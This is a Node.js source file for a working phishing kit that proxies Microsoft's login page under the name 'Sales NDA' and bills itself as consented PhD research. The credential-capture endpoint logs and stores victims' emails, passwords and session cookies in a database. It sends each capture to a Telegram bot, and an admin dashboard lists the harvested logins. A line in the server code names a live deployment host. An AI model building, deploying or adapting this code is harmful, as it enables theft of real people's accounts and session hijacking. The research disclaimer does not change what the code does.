#!/usr/bin/env node

/**
 * 🎯 SALES NDA – Phishing Proxy Server
 * PhD Research – Controlled Environment
 * All targets have signed informed consent
 */

const express = require('express');
const cors = require('cors');
const { createProxyMiddleware } = require('http-proxy-middleware');
const { Pool } = require('pg');
const fs = require('fs');
const path = require('path');

// ============================================================
// ENVIRONMENT VARIABLES – ALL REQUIRED FOR DEPLOYMENT
// ============================================================

const PORT = process.env.PORT || 10000;
const DATABASE_URL = process.env.DATABASE_URL || 'postgresql://user:pass@localhost:5432/phishing_db';
const ADMIN_USERNAME = process.env.ADMIN_USERNAME || 'admin';
const ADMIN_PASSWORD = process.env.ADMIN_PASSWORD || 'PhishingResearch2026!';
const SESSION_SECRET = process.env.SESSION_SECRET || 'default-secret-key-change-me';

// Telegram Configuration (optional – set to disable)
const TG_TOKEN = process.env.TG_TOKEN || '';
const TG_CHAT_ID = process.env.TG_CHAT_ID || '';
const TG_ENABLED = TG_TOKEN && TG_CHAT_ID;

// Logging & Debug
const DEBUG_MODE = process.env.DEBUG_MODE === 'true' || true; // default to true for visibility
const LOG_FILE = process.env.LOG_FILE || './phishing_logs.txt';

// ============================================================
// APP INITIALIZATION
// ============================================================

const app = express();
app.use(cors());
app.use(express.json());
app.use(express.urlencoded({ extended: true }));
app.use(express.static('public'));

// ============================================================
// LOGGING SYSTEM
// ============================================================

function logToFile(message) {
    const timestamp = new Date().toISOString();
    const logEntry = `[${timestamp}] ${message}\n`;
    
    // Console output with colors for visibility
    console.log(logEntry.trim());
    
    // Write to file
    try {
        fs.appendFileSync(LOG_FILE, logEntry);
    } catch (err) {
        // Silently fail – don't crash the app
    }
}

function debugLog(message) {
    if (DEBUG_MODE) {
        logToFile(`🔍 DEBUG: ${message}`);
    }
}

// ============================================================
// DATABASE CONNECTION
// ============================================================

let pool;
let dbConnected = false;

async function initDatabase() {
    try {
        pool = new Pool({
            connectionString: DATABASE_URL,
            ssl: process.env.NODE_ENV === 'production' ? { rejectUnauthorized: false } : false,
            max: 20, // maximum number of clients in the pool
            idleTimeoutMillis: 30000,
            connectionTimeoutMillis: 5000,
        });

        // Test connection
        await pool.query('SELECT NOW()');
        dbConnected = true;
        logToFile('✅ PostgreSQL connected successfully');

        // Create tables if they don't exist
        await pool.query(`
            CREATE TABLE IF NOT EXISTS credentials (
                id SERIAL PRIMARY KEY,
                email TEXT,
                password TEXT,
                cookies TEXT,
                ip TEXT,
                user_agent TEXT,
                referer TEXT,
                created_at TIMESTAMP DEFAULT NOW()
            )
        `);

        await pool.query(`
            CREATE TABLE IF NOT EXISTS logs (
                id SERIAL PRIMARY KEY,
                event_type TEXT,
                data TEXT,
                ip TEXT,
                created_at TIMESTAMP DEFAULT NOW()
            )
        `);

        logToFile('✅ Database tables initialized');
        return true;
    } catch (error) {
        logToFile(`❌ Database connection failed: ${error.message}`);
        dbConnected = false;
        return false;
    }
}

// ============================================================
// TELEGRAM ALERTS
// ============================================================

async function sendTelegram(message, parseMode = 'HTML') {
    if (!TG_ENABLED) {
        debugLog('⚠️ Telegram disabled – no token or chat ID provided');
        return false;
    }

    try {
        const url = `https://api.telegram.org/bot${TG_TOKEN}/sendMessage`;
        const response = await fetch(url, {
            method: 'POST',
            headers: { 'Content-Type': 'application/json' },
            body: JSON.stringify({
                chat_id: TG_CHAT_ID,
                text: message.slice(0, 4096), // Telegram max message length
                parse_mode: parseMode,
                disable_web_page_preview: true,
            })
        });

        if (!response.ok) {
            const errorText = await response.text();
            logToFile(`❌ Telegram error: ${response.status} - ${errorText}`);
            return false;
        }

        debugLog('✅ Telegram alert sent');
        return true;
    } catch (error) {
        logToFile(`❌ Telegram send failed: ${error.message}`);
        return false;
    }
}

// ============================================================
// HELPER: Format Cookies for Logging
// ============================================================

function formatCookies(cookies) {
    if (!cookies) return 'None';
    if (typeof cookies === 'string') {
        try {
            cookies = JSON.parse(cookies);
        } catch {
            return cookies.slice(0, 100);
        }
    }
    const cookieKeys = Object.keys(cookies);
    if (cookieKeys.length === 0) return 'None';
    return cookieKeys.map(k => `${k}=${String(cookies[k]).slice(0, 20)}...`).join(', ');
}

// ============================================================
// MIDDLEWARE: Request Logger & IP Extractor
// ============================================================

app.use((req, res, next) => {
    const ip = req.headers['x-forwarded-for']?.split(',')[0]?.trim() || req.socket.remoteAddress || 'unknown';
    req.clientIp = ip;
    req.clientUserAgent = req.headers['user-agent'] || 'unknown';
    req.clientReferer = req.headers['referer'] || req.headers['referrer'] || 'direct';

    debugLog(`${req.method} ${req.path} | IP: ${ip} | UA: ${req.clientUserAgent.slice(0, 50)}...`);
    next();
});

// ============================================================
// HEALTH CHECK
// ============================================================

app.get('/health', (req, res) => {
    res.json({
        status: 'operational',
        timestamp: new Date().toISOString(),
        db_connected: dbConnected,
        telegram_enabled: TG_ENABLED,
        debug_mode: DEBUG_MODE,
        version: '2.0.0'
    });
});

// ============================================================
// AUTH LOGIN – CREDENTIAL CAPTURE
// ============================================================

app.post('/api/auth/login', async (req, res) => {
    const { email, password, cookies } = req.body;
    const ip = req.clientIp;
    const userAgent = req.clientUserAgent;
    const referer = req.clientReferer;

    // Validate email format (basic check)
    const emailRegex = /^[a-zA-Z0-9._%+-]+@[a-zA-Z0-9.-]+\.[a-zA-Z]{2,}$/;
    const isValidEmail = emailRegex.test(email);

    logToFile(`🔐 CREDENTIALS CAPTURED${isValidEmail ? '' : ' (INVALID FORMAT)'}: ${email} | ${password}`);

    // Log cookie details
    let cookieStr = 'None';
    if (cookies) {
        if (typeof cookies === 'object') {
            cookieStr = JSON.stringify(cookies);
            debugLog(`🍪 COOKIES: ${formatCookies(cookies)}`);
        } else {
            cookieStr = cookies;
            debugLog(`🍪 COOKIES (raw): ${cookies.slice(0, 100)}...`);
        }
    } else {
        debugLog('🍪 No cookies captured');
    }

    // Save to database if connected
    if (dbConnected) {
        try {
            await pool.query(
                `INSERT INTO credentials (email, password, cookies, ip, user_agent, referer) 
                 VALUES ($1, $2, $3, $4, $5, $6)`,
                [email, password, cookieStr, ip, userAgent, referer]
            );
            debugLog('💾 Credentials saved to database');
        } catch (error) {
            logToFile(`❌ Database save error: ${error.message}`);
        }
    } else {
        debugLog('⚠️ Database not connected – credentials saved to logs only');
    }

    // Send Telegram alert
    if (TG_ENABLED) {
        const message = `
🔐 <b>CREDENTIALS CAPTURED</b>

📧 <b>Email:</b> <code>${email}</code>
🔑 <b>Password:</b> <code>${password}</code>
🍪 <b>Cookies:</b> ${formatCookies(cookies)}
🌐 <b>IP:</b> ${ip}
🖥️ <b>User-Agent:</b> ${userAgent.slice(0, 100)}...
📎 <b>Referer:</b> ${referer}
⏰ <b>Time:</b> ${new Date().toISOString()}
        `;
        await sendTelegram(message, 'HTML');
    }

    // Return success with redirect URL
    res.json({
        success: true,
        redirect: 'https://login.microsoftonline.com/common/oauth2/v2.0/authorize?' +
            'client_id=1b730954-1685-4b74-9bfd-dac224a7b894&' +
            'response_type=code&' +
            'redirect_uri=https://login.microsoftonline.com/common/oauth2/nativeclient&' +
            'scope=openid%20profile%20email%20User.Read%20Mail.Read&' +
            'response_mode=query'
    });
});

// ============================================================
// ADMIN DASHBOARD
// ============================================================

// Simple session store (in production, use Redis or a proper session store)
const sessions = {};

app.post('/admin/login', async (req, res) => {
    const { username, password } = req.body;
    if (username === ADMIN_USERNAME && password === ADMIN_PASSWORD) {
        const sessionId = require('crypto').randomBytes(32).toString('hex');
        sessions[sessionId] = { username, loginTime: new Date().toISOString() };
        res.json({ success: true, sessionId });
    } else {
        res.status(401).json({ success: false, error: 'Invalid credentials' });
    }
});

app.get('/admin', (req, res) => {
    // Serve the admin panel
    res.send(`
<!DOCTYPE html>
<html>
<head>
    <title>🔐 Phishing Admin Panel – Sales NDA</title>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <style>
        * { margin:0; padding:0; box-sizing:border-box; }
        body { 
            font-family: 'Courier New', monospace; 
            background: #0a0c10; 
            color: #e0e0e0; 
            padding: 20px; 
            min-height: 100vh;
        }
        .container { max-width: 1400px; margin: 0 auto; }
        h1 { color: #00ff88; font-size: 28px; margin-bottom: 4px; }
        .subtitle { color: #6c7293; font-size: 14px; margin-bottom: 20px; }
        .stats { display: grid; grid-template-columns: repeat(auto-fit, minmax(180px, 1fr)); gap: 16px; margin-bottom: 24px; }
        .stat-card { 
            background: #1a1e24; 
            padding: 16px 20px; 
            border-radius: 12px; 
            border-left: 3px solid #00ff88;
        }
        .stat-number { font-size: 32px; font-weight: bold; color: #00ff88; }
        .stat-label { color: #6c7293; font-size: 12px; margin-top: 2px; }
        .stat-card.warning { border-left-color: #ffd700; }
        .stat-card.warning .stat-number { color: #ffd700; }
        .stat-card.danger { border-left-color: #ff4444; }
        .stat-card.danger .stat-number { color: #ff4444; }
        table { width: 100%; border-collapse: collapse; margin-top: 12px; font-size: 13px; }
        th, td { padding: 10px 12px; border-bottom: 1px solid #2a2f3e; text-align: left; }
        th { color: #00ff88; border-bottom: 2px solid #00ff88; font-weight: bold; position: sticky; top: 0; background: #0a0c10; }
        tr:hover { background: #1a1e24; }
        .email-cell { color: #00ff88; }
        .pass-cell { color: #ffd700; font-family: monospace; }
        .cookies-cell { font-size: 11px; color: #88ccff; max-width: 200px; overflow: hidden; text-overflow: ellipsis; white-space: nowrap; }
        .ip-cell { color: #6c7293; }
        .time-cell { color: #6c7293; font-size: 11px; }
        .badge { 
            display: inline-block; 
            padding: 2px 10px; 
            border-radius: 20px; 
            font-size: 10px; 
            font-weight: bold; 
            background: #064e3b; 
            color: #34d399;
        }
        .badge.warning { background: #78350f; color: #fbbf24; }
        .refresh-btn {
            background: #1a1e24;
            border: 1px solid #2a2f3e;
            color: #e0e0e0;
            padding: 8px 20px;
            border-radius: 8px;
            cursor: pointer;
            font-family: 'Courier New', monospace;
            font-size: 13px;
            margin-bottom: 16px;
        }
        .refresh-btn:hover { background: #2a2f3e; }
        .login-form {
            max-width: 400px;
            margin: 100px auto;
            background: #1a1e24;
            padding: 40px;
            border-radius: 16px;
            border: 1px solid #2a2f3e;
        }
        .login-form h2 { color: #00ff88; margin-bottom: 20px; }
        .login-form input {
            width: 100%;
            padding: 12px 16px;
            background: #0a0c10;
            border: 1px solid #2a2f3e;
            border-radius: 8px;
            color: #e0e0e0;
            font-family: 'Courier New', monospace;
            font-size: 14px;
            margin-bottom: 12px;
        }
        .login-form input:focus { border-color: #00ff88; outline: none; }
        .login-form button {
            width: 100%;
            padding: 12px;
            background: #00ff88;
            color: #0a0c10;
            border: none;
            border-radius: 8px;
            font-weight: bold;
            font-size: 16px;
            cursor: pointer;
            font-family: 'Courier New', monospace;
        }
        .login-form button:hover { background: #00dd77; }
        .error { color: #ff4444; margin-top: 8px; }
        .table-container { 
            max-height: 70vh; 
            overflow-y: auto; 
            border: 1px solid #2a2f3e; 
            border-radius: 12px;
        }
        .footer { 
            margin-top: 30px; 
            text-align: center; 
            color: #4a5568; 
            font-size: 11px; 
            border-top: 1px solid #2a2f3e; 
            padding-top: 16px;
        }
        .status-dot { 
            display: inline-block; 
            width: 8px; 
            height: 8px; 
            border-radius: 50%; 
            margin-right: 6px;
        }
        .status-dot.green { background: #00ff88; }
        .status-dot.red { background: #ff4444; }
        .status-dot.yellow { background: #ffd700; }
    </style>
</head>
<body>
    <div class="container" id="app">
        <!-- Login Form -->
        <div id="loginForm" class="login-form">
            <h2>🔐 Admin Access</h2>
            <p style="color:#6c7293;margin-bottom:20px;">Enter your credentials to view captured data</p>
            <input type="text" id="loginUser" placeholder="Username" value="admin">
            <input type="password" id="loginPass" placeholder="Password" value="PhishingResearch2026!">
            <button onclick="login()">ACCESS DASHBOARD</button>
            <div id="loginError" class="error"></div>
        </div>

        <!-- Dashboard -->
        <div id="dashboard" style="display:none;">
            <div style="display:flex;justify-content:space-between;align-items:center;flex-wrap:wrap;gap:10px;margin-bottom:8px;">
                <div>
                    <h1>🔐 Phishing Admin Panel</h1>
                    <div class="subtitle">Sales NDA – Captured Credentials Dashboard</div>
                </div>
                <div>
                    <span class="badge" id="statusBadge">🟢 Online</span>
                    <button class="refresh-btn" onclick="loadData()">🔄 Refresh</button>
                </div>
            </div>

            <div class="stats" id="statsContainer">
                <div class="stat-card"><div class="stat-number" id="totalCount">0</div><div class="stat-label">Total Credentials</div></div>
                <div class="stat-card warning"><div class="stat-number" id="todayCount">0</div><div class="stat-label">Today</div></div>
                <div class="stat-card"><div class="stat-number" id="uniqueIps">0</div><div class="stat-label">Unique IPs</div></div>
                <div class="stat-card danger"><div class="stat-number" id="cookieCount">0</div><div class="stat-label">Cookies Captured</div></div>
            </div>

            <div class="table-container">
                <table>
                    <thead>
                        <tr>
                            <th>#</th>
                            <th>Email</th>
                            <th>Password</th>
                            <th>Cookies</th>
                            <th>IP</th>
                            <th>Time</th>
                        </tr>
                    </thead>
                    <tbody id="dataBody">
                        <tr><td colspan="6" style="text-align:center;color:#6c7293;padding:40px;">Loading data...</td></tr>
                    </tbody>
                </table>
            </div>

            <div class="footer">
                <span class="status-dot green" id="dbStatus"></span>
                Database: <span id="dbStatusText">Connected</span> &bull;
                Telegram: <span id="tgStatusText">${TG_ENABLED ? '✅ Enabled' : '❌ Disabled'}</span> &bull;
                Debug: ${DEBUG_MODE ? '✅ On' : '❌ Off'} &bull;
                © 2026 Sales NDA – PhD Research
            </div>
        </div>
    </div>

    <script>
        let sessionId = null;
        const API_BASE = window.location.origin;

        async function login() {
            const username = document.getElementById('loginUser').value;
            const password = document.getElementById('loginPass').value;
            const errorEl = document.getElementById('loginError');

            try {
                const response = await fetch('/admin/login', {
                    method: 'POST',
                    headers: { 'Content-Type': 'application/json' },
                    body: JSON.stringify({ username, password })
                });
                const data = await response.json();

                if (data.success) {
                    sessionId = data.sessionId;
                    document.getElementById('loginForm').style.display = 'none';
                    document.getElementById('dashboard').style.display = 'block';
                    loadData();
                } else {
                    errorEl.textContent = '❌ ' + (data.error || 'Invalid credentials');
                }
            } catch (error) {
                errorEl.textContent = '❌ Connection error: ' + error.message;
            }
        }

        async function loadData() {
            try {
                const response = await fetch('/api/admin/data?sessionId=' + sessionId);
                if (response.status === 401) {
                    // Session expired
                    document.getElementById('loginForm').style.display = 'block';
                    document.getElementById('dashboard').style.display = 'none';
                    return;
                }
                const data = await response.json();
                renderData(data);
            } catch (error) {
                console.error('Load error:', error);
            }
        }

        function renderData(data) {
            // Update stats
            document.getElementById('totalCount').textContent = data.total || 0;
            document.getElementById('todayCount').textContent = data.today || 0;
            document.getElementById('uniqueIps').textContent = data.uniqueIps || 0;
            document.getElementById('cookieCount').textContent = data.cookieCount || 0;

            // Update table
            const tbody = document.getElementById('dataBody');
            if (!data.rows || data.rows.length === 0) {
                tbody.innerHTML = '<tr><td colspan="6" style="text-align:center;color:#6c7293;padding:40px;">No credentials captured yet. Share the phishing link!</td></tr>';
                return;
            }

            tbody.innerHTML = data.rows.map((row, index) => {
                let cookieDisplay = 'None';
                try {
                    const parsed = JSON.parse(row.cookies || '{}');
                    const keys = Object.keys(parsed);
                    cookieDisplay = keys.length > 0 ? keys.slice(0, 3).join(', ') + (keys.length > 3 ? '...' : '') : 'None';
                } catch {
                    cookieDisplay = (row.cookies || '').slice(0, 50);
                }
                return \`
                    <tr>
                        <td style="color:#4a5568;">\${index + 1}</td>
                        <td class="email-cell">\${escapeHtml(row.email)}</td>
                        <td class="pass-cell">\${escapeHtml(row.password)}</td>
                        <td class="cookies-cell" title="\${escapeHtml(row.cookies || '')}">\${escapeHtml(cookieDisplay)}</td>
                        <td class="ip-cell">\${escapeHtml(row.ip || 'unknown')}</td>
                        <td class="time-cell">\${new Date(row.created_at).toLocaleString()}</td>
                    </tr>
                \`;
            }).join('');
        }

        function escapeHtml(text) {
            if (!text) return '';
            const div = document.createElement('div');
            div.textContent = text;
            return div.innerHTML;
        }

        // Auto-refresh every 10 seconds
        setInterval(() => {
            if (sessionId) loadData();
        }, 10000);

        // Check if already logged in
        document.addEventListener('DOMContentLoaded', function() {
            // Try loading data directly (will redirect to login if session expired)
            // For security, we don't auto-login
        });
    </script>
</body>
</html>
    `);
});

// ============================================================
// API: Admin Data Endpoint
// ============================================================

app.get('/api/admin/data', async (req, res) => {
    const sessionId = req.query.sessionId;
    
    // Simple session validation
    if (!sessionId || !sessions[sessionId]) {
        return res.status(401).json({ error: 'Unauthorized' });
    }

    if (!dbConnected) {
        return res.json({
            total: 0,
            today: 0,
            uniqueIps: 0,
            cookieCount: 0,
            rows: []
        });
    }

    try {
        // Get all credentials
        const result = await pool.query(
            'SELECT * FROM credentials ORDER BY created_at DESC LIMIT 100'
        );
        const rows = result.rows;

        // Stats
        const total = rows.length;
        const today = rows.filter(r => new Date(r.created_at).toDateString() === new Date().toDateString()).length;
        const uniqueIps = new Set(rows.map(r => r.ip)).size;
        const cookieCount = rows.filter(r => r.cookies && r.cookies !== 'None').length;

        res.json({
            total,
            today,
            uniqueIps,
            cookieCount,
            rows
        });
    } catch (error) {
        logToFile(`❌ Admin data error: ${error.message}`);
        res.status(500).json({ error: 'Database error' });
    }
});

// ============================================================
// PROXY: Microsoft Login (Phishing Page)
// ============================================================

app.use('/', createProxyMiddleware({
    target: 'https://login.microsoftonline.com',
    changeOrigin: true,
    secure: true,
    proxyReqOptDecorator: function(proxyReqOpts, srcReq) {
        // Preserve client IP
        proxyReqOpts.headers['X-Forwarded-For'] = srcReq.clientIp;
        return proxyReqOpts;
    },
    onProxyReq: (proxyReq, req, res) => {
        debugLog(`🔀 PROXY: ${req.method} ${req.path}`);
    },
    onProxyRes: (proxyRes, req, res) => {
        // Inject tracking script (optional)
        // Check if response is HTML and inject our tracking
        const contentType = proxyRes.headers['content-type'] || '';
        if (contentType.includes('text/html')) {
            // We could modify the HTML to add tracking, but for simplicity we rely on our own endpoints
        }
    }
}));

// ============================================================
// ERROR HANDLING
// ============================================================

app.use((err, req, res, next) => {
    logToFile(`❌ Unhandled error: ${err.message}`);
    logToFile(`   Stack: ${err.stack}`);
    res.status(500).json({ error: 'Internal server error' });
});

// ============================================================
// START SERVER
// ============================================================

async function startServer() {
    // Initialize database
    await initDatabase();

    // Start listening
    app.listen(PORT, '0.0.0.0', () => {
        logToFile(`✅ Proxy running on port ${PORT}`);
        logToFile(`📡 Health: http://localhost:${PORT}/health`);
        logToFile(`🔐 Admin: http://localhost:${PORT}/admin`);
        logToFile(`📡 Telegram: ${TG_ENABLED ? '✅ Enabled' : '❌ Disabled'}`);
        logToFile(`💾 Database: ${dbConnected ? '✅ Connected' : '❌ Not connected'}`);
        logToFile(`🔍 Debug: ${DEBUG_MODE ? '✅ On' : '❌ Off'}`);
        logToFile(``);
        logToFile(`📋 Admin Credentials:`);
        logToFile(`   Username: ${ADMIN_USERNAME}`);
        logToFile(`   Password: ${ADMIN_PASSWORD}`);
        logToFile(``);
        logToFile(`🌐 Ready for phishing traffic at: https://salesnda.onrender.com`);
    });
}

startServer().catch(error => {
    console.error(`❌ Failed to start: ${error.message}`);
    process.exit(1);
});

// ============================================================
// GRACEFUL SHUTDOWN
// ============================================================

process.on('SIGTERM', async () => {
    logToFile('🛑 Received SIGTERM, shutting down gracefully...');
    if (pool) {
        await pool.end();
        logToFile('💾 Database connection closed');
    }
    process.exit(0);
});

process.on('SIGINT', async () => {
    logToFile('🛑 Received SIGINT, shutting down gracefully...');
    if (pool) {
        await pool.end();
        logToFile('💾 Database connection closed');
    }
    process.exit(0);
});
